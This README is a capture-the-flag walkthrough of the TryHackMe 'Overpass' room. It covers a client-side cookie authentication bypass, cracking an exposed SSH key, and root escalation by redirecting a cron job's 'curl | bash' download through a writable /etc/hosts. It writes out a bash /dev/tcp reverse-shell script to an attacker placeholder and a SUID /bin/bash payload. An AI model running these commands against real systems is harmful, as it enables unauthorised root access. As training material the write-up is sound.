# Overpass — TryHackMe Walkthrough

A walkthrough of the **Overpass** room on TryHackMe, covering network reconnaissance, web directory enumeration, and a broken-authentication issue in the custom web application. Inspection of the client-side JavaScript reveals that the administrator area trusts a client-controlled `SessionToken` cookie. Setting the cookie to the expected value grants access to `/admin`, where an SSH private key is exposed. The key is cracked with `ssh2john` and John the Ripper, allowing SSH access as `james`.

After retrieving the user flag, local enumeration reveals a root cron job that downloads and executes `buildscript.sh` from `overpass.thm`. Because the `james` account can modify `/etc/hosts`, the hostname can be redirected to the attacker's machine. By serving a matching directory structure and a controlled script from the attacker's HTTP server, the cron job can be made to execute attacker-controlled commands as root. The report also documents an alternative payload that sets the SUID bit on `/bin/bash`.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, callback addresses, credentials, SSH keys, and flags are lab-specific. Do not reuse recovered secrets or test these techniques against third-party systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Overpass |
| Difficulty | Easy |
| Operating System | Ubuntu 18.04.4 LTS (shown in the SSH login screenshot) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80) |
| Web Application | Custom Overpass administrator portal |
| Initial Weakness | Broken authentication through a client-controlled cookie |
| Initial Access | Exposed SSH private key in `/admin` |
| User Access | `james` |
| Privilege Escalation | Root cron job + writable `/etc/hosts` + attacker-controlled download |
| Alternative Escalation | Cron-executed script sets SUID on `/bin/bash` |
| Final Access | Root |

## Scope

The assessment covers the exposed SSH and HTTP services, web content enumeration, analysis of the login JavaScript, manipulation of the `SessionToken` cookie, retrieval and cracking of the exposed SSH private key, SSH access as `james`, and local privilege escalation through a root-owned scheduled task. The final escalation abuses a hostname resolution weakness: the target resolves `overpass.thm` through a user-writable `/etc/hosts` file and downloads a shell script from that hostname.

## Objectives

- Enumerate exposed ports and identify the web application.
- Discover the `/admin` page using Gobuster.
- Inspect `login.js` and identify the client-side authentication logic.
- Set the `SessionToken` cookie to the value expected by the application.
- Access `/admin` and retrieve the exposed SSH private key.
- Convert the SSH key with `ssh2john` and crack its passphrase using John the Ripper.
- Authenticate over SSH as `james` and retrieve `user.txt`.
- Inspect cron jobs and identify the root task that downloads `buildscript.sh`.
- Use the writable `/etc/hosts` file to redirect `overpass.thm` to the attacking machine.
- Recreate the expected web path and host a controlled `buildscript.sh`.
- Receive a root reverse shell and retrieve `root.txt`.
- Review the alternative SUID `/bin/bash` escalation demonstrated in the report.

## Skills & Tools

`Nmap` · `Gobuster` · `Browser DevTools` · `Cookie Editor` · `Broken Authentication` · `SSH` · `ssh2john` · `John the Ripper` · `LinPEAS` · `Cron Enumeration` · `/etc/hosts` · `Python HTTP Server` · `Netcat` · `SUID`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster discovers /admin
        |
        v
Inspect login.js
        |
        v
Client-side SessionToken trust
        |
        v
Set SessionToken=statusOrCookie
        |
        v
Access /admin and retrieve SSH private key
        |
        v
ssh2john + John the Ripper
        |
        v
SSH as james
        |
        +----> user.txt
        |
        v
Inspect root cron job
        |
        v
Cron downloads overpass.thm/downloads/src/buildscript.sh
        |
        v
Writable /etc/hosts redirects overpass.thm to attacker
        |
        v
Host matching path and controlled buildscript.sh
        |
        v
Root cron executes attacker-controlled script
        |
        v
Root shell and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report's scan identifies SSH on port `22` and HTTP on port `80`. The web service is the primary initial attack surface, while SSH becomes useful after the private key is recovered.

![Overpass walkthrough evidence 01](assets/overpass-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report discovers an `/admin` page.

![Overpass walkthrough evidence 02](assets/overpass-stage-02.png)

### 3. Broken Authentication — Inspect `login.js`

Open the login page and inspect its client-side JavaScript. The report identifies a `login.js` function that checks the `SessionToken` cookie. The code compares the cookie value with a fixed string and redirects the browser to `/admin` when the expected value is present.

This is a broken-authentication design: authorization is effectively decided by a value that the client can create or modify. Authentication and authorization decisions must instead be enforced and validated on the server.

![Overpass walkthrough evidence 03](assets/overpass-stage-03.png)

### 4. Modify the `SessionToken` Cookie

Use a browser cookie editor or the developer tools' storage panel to create or update the `SessionToken` cookie. The report sets its value to the string shown in the JavaScript comparison:

```text
Cookie name:  SessionToken
Cookie value: statusOrCookie
```

Save the cookie and reload the administrator page.

![Overpass walkthrough evidence 04](assets/overpass-stage-04.png)

### 5. Access `/admin` and Retrieve the SSH Private Key

After saving the cookie, navigate to `/admin`. The report shows that the administrator area becomes accessible and exposes an SSH private key in the page.

![Overpass walkthrough evidence 05](assets/overpass-stage-05.png)

Treat the private key as sensitive. Do not publish the key or include its contents in the repository.

### 6. Crack the SSH Private-Key Passphrase

Save the exposed key locally as `ssh-key` and convert it to a John the Ripper format:

```bash
ssh2john ssh-key > secretKey.hash
```

Run John with an appropriate wordlist:

```bash
john --wordlist=<WORDLIST_PATH> secretKey.hash
```

Display the recovered result:

```bash
john --show secretKey.hash
```

The report shows a successful passphrase recovery. The passphrase is omitted from this public write-up.

![Overpass walkthrough evidence 06](assets/overpass-stage-06.png)

### 7. SSH Access as `james`

Use the recovered key and passphrase to connect to the target:

```bash
chmod 600 ssh-key
ssh -i ssh-key james@<TARGET_IP>
```

When prompted, enter the passphrase recovered in the previous stage. The report confirms a successful login to Ubuntu 18.04.4 LTS as `james`.

![Overpass walkthrough evidence 07](assets/overpass-stage-07.png)

### 8. Retrieve the User Flag

Inspect the home directory and read the user flag:

```bash
whoami
ls -la
cat user.txt
```

The report shows the user flag in the `james` home directory.

### 9. Enumerate Scheduled Tasks

During manual enumeration, inspect the system crontab:

```bash
cat /etc/crontab
```

The report identifies a root-owned scheduled task that periodically runs a command equivalent to:

```bash
curl overpass.thm/downloads/src/buildscript.sh | bash
```

This is the important privilege-escalation opportunity: the scheduled command retrieves a script from a hostname that the compromised user can influence through `/etc/hosts`.

![Overpass walkthrough evidence 08](assets/overpass-stage-08.png)

### 10. Prepare a Local HTTP Server

The report uses a Python HTTP server to host the replacement script from the attacking machine. The target's cron job expects the following URL path:

```text
/downloads/src/buildscript.sh
```

Therefore, create the same directory structure on the attacking machine and place the controlled script at that exact path.

Start a Python HTTP server from the directory that contains `downloads/`:

```bash
python3 -m http.server 80
```

The report shows the HTTP server listening on port `80`.

![Overpass walkthrough evidence 09](assets/overpass-stage-09.png)

### 11. Run LinPEAS and Confirm the Writable File

The report also transfers and runs LinPEAS to confirm the local privilege-escalation findings. Start a temporary HTTP server on the attacking machine in the directory containing `linpeas.sh`, then retrieve it from the SSH session:

```bash
wget http://<ATTACKER_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

The LinPEAS output identifies `/etc/hosts` as writable by the current user. This permission is central to the hostname-redirection technique.

![Overpass walkthrough evidence 10](assets/overpass-stage-10.png)

The report's cron output and LinPEAS findings together establish the chain: a root task fetches a script by hostname, and the current user can change how that hostname resolves.

![Overpass walkthrough evidence 11](assets/overpass-stage-11.png)

### 12. Redirect `overpass.thm` Through `/etc/hosts`

Edit `/etc/hosts` so that `overpass.thm` resolves to the attacking machine's TryHackMe VPN address rather than the original loopback address.

```bash
sudo nano /etc/hosts
```

Add or update the mapping using the attacker's actual lab VPN address:

```text
<ATTACKER_TUN0_IP> overpass.thm
```

The report uses its own lab VPN address in the screenshot; use the address assigned to your current VPN session rather than copying that historical value.

![Overpass walkthrough evidence 12](assets/overpass-stage-12.png)

Verify the resulting hosts-file entry:

```bash
cat /etc/hosts
```

![Overpass walkthrough evidence 13](assets/overpass-stage-13.png)

### 13. Recreate the Expected Directory Structure

On the attacking machine, create the directory path expected by the cron job:

```bash
mkdir -p downloads/src
cd downloads/src
```

The hosted directory tree must resolve to:

```text
downloads/
└── src/
    └── buildscript.sh
```

![Overpass walkthrough evidence 14](assets/overpass-stage-14.png)

The report creates the directories and opens `buildscript.sh` for editing:

```bash
gedit buildscript.sh
```

Use any text editor available on the attacking machine.

![Overpass walkthrough evidence 15](assets/overpass-stage-15.png)

### 14. Prepare the Root Reverse-Shell Script

The report's modified script uses Bash to connect back to the attacking machine. The screenshot shows a callback to the lab VPN address on port `5555`.

Example script structure:

```bash
#!/bin/bash
bash -c 'bash -i >& /dev/tcp/<ATTACKER_TUN0_IP>/5555 0>&1'
```

Save the script as:

```text
downloads/src/buildscript.sh
```

![Overpass walkthrough evidence 16](assets/overpass-stage-16.png)

### 15. Start the Listener and Wait for the Cron Job

Start a Netcat listener on the port used in the script:

```bash
nc -nvlp 5555
```

Keep the Python HTTP server running on port `80` and the Netcat listener running on port `5555`. When the target's scheduled task next requests `overpass.thm/downloads/src/buildscript.sh`, the modified hosts entry directs the request to the attacking machine. The task then executes the returned script in its root context.

![Overpass walkthrough evidence 17](assets/overpass-stage-17.png)

### 16. Verify Root Access and Retrieve `root.txt`

The report shows the incoming reverse-shell connection and a root prompt. Verify the identity and retrieve the root flag:

```bash
whoami
id
cat root.txt
```

The final output confirms root access and displays the contents of `root.txt`.

![Overpass walkthrough evidence 18](assets/overpass-stage-18.png)

### 17. Alternative Privilege-Escalation Method — SUID `/bin/bash`

The report also documents an alternative payload for `buildscript.sh`: instead of opening a reverse shell, it changes the permissions of Bash to set the SUID bit.

```bash
#!/bin/bash
chmod +s /bin/bash
```

![Overpass walkthrough evidence 19](assets/overpass-stage-19.png)

After the cron job executes the script, return to the SSH session and launch Bash in privileged mode:

```bash
/bin/bash -p
whoami
```

The screenshot shows that Bash runs with root privileges. This is an alternative to the reverse-shell method above; it uses the same cron-job and hostname-redirection weakness.

![Overpass walkthrough evidence 20](assets/overpass-stage-20.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Client-side authentication trusts a fixed cookie value | Critical | Allows an unauthenticated user to bypass the login flow and access `/admin` |
| SSH private key exposed in administrator page | High | Enables offline passphrase cracking and subsequent SSH access |
| SSH private-key passphrase recoverable with wordlist attack | High | Enables authenticated access as `james` |
| Root cron job downloads and executes a script over HTTP | Critical | Allows remote content to be executed with root privileges |
| `/etc/hosts` writable by `james` | Critical | Allows redirection of the hostname used by the privileged cron job |
| Root cron task executes attacker-controlled `buildscript.sh` | Critical | Provides root reverse shell or SUID Bash through script substitution |

## Remediation Recommendations

- Perform all authentication and authorization checks on the server. Never trust a client-controlled cookie as proof of authentication.
- Use unpredictable, server-generated session identifiers and validate sessions server-side.
- Set session cookies with `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
- Remove private keys from web-accessible pages and rotate any exposed keys immediately.
- Protect SSH private keys with strong passphrases and restrict authorized keys to the minimum required accounts.
- Ensure `/etc/hosts` is owned by root and not writable by unprivileged users.
- Do not use mutable hostname resolution for privileged download operations.
- Avoid downloading and executing remote scripts from root cron jobs. If automation is required, use a locally stored, root-owned script with verified integrity.
- Use HTTPS and cryptographic signature verification for any remotely retrieved automation artifacts.
- Restrict cron job permissions and audit scripts, directories, and files used by privileged scheduled tasks.
- Remove unnecessary SUID permissions and monitor changes to sensitive binaries such as `/bin/bash`.
- Monitor unexpected outbound connections and changes to `/etc/hosts`, cron configuration, and privileged scripts.

## References

- [TryHackMe — Overpass](https://tryhackme.com/room/overpass)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [John the Ripper](https://www.openwall.com/john/)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [GTFOBins — Bash](https://gtfobins.github.io/gtfobins/bash/)

---

*All 20 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap, Gobuster, login JavaScript, cookie editor, administrator page/private key, SSH-key cracking, SSH login and user flag, crontab, Python HTTP server, LinPEAS output, cron and writable-file findings, hosts-file edit, verified hosts mapping, attacker directory structure, script creation, reverse-shell payload, Netcat listener, root reverse shell and root flag, alternative SUID Bash payload, and privileged Bash verification. Commands are copyable; target and callback addresses use placeholders, and recovered secrets are omitted.*
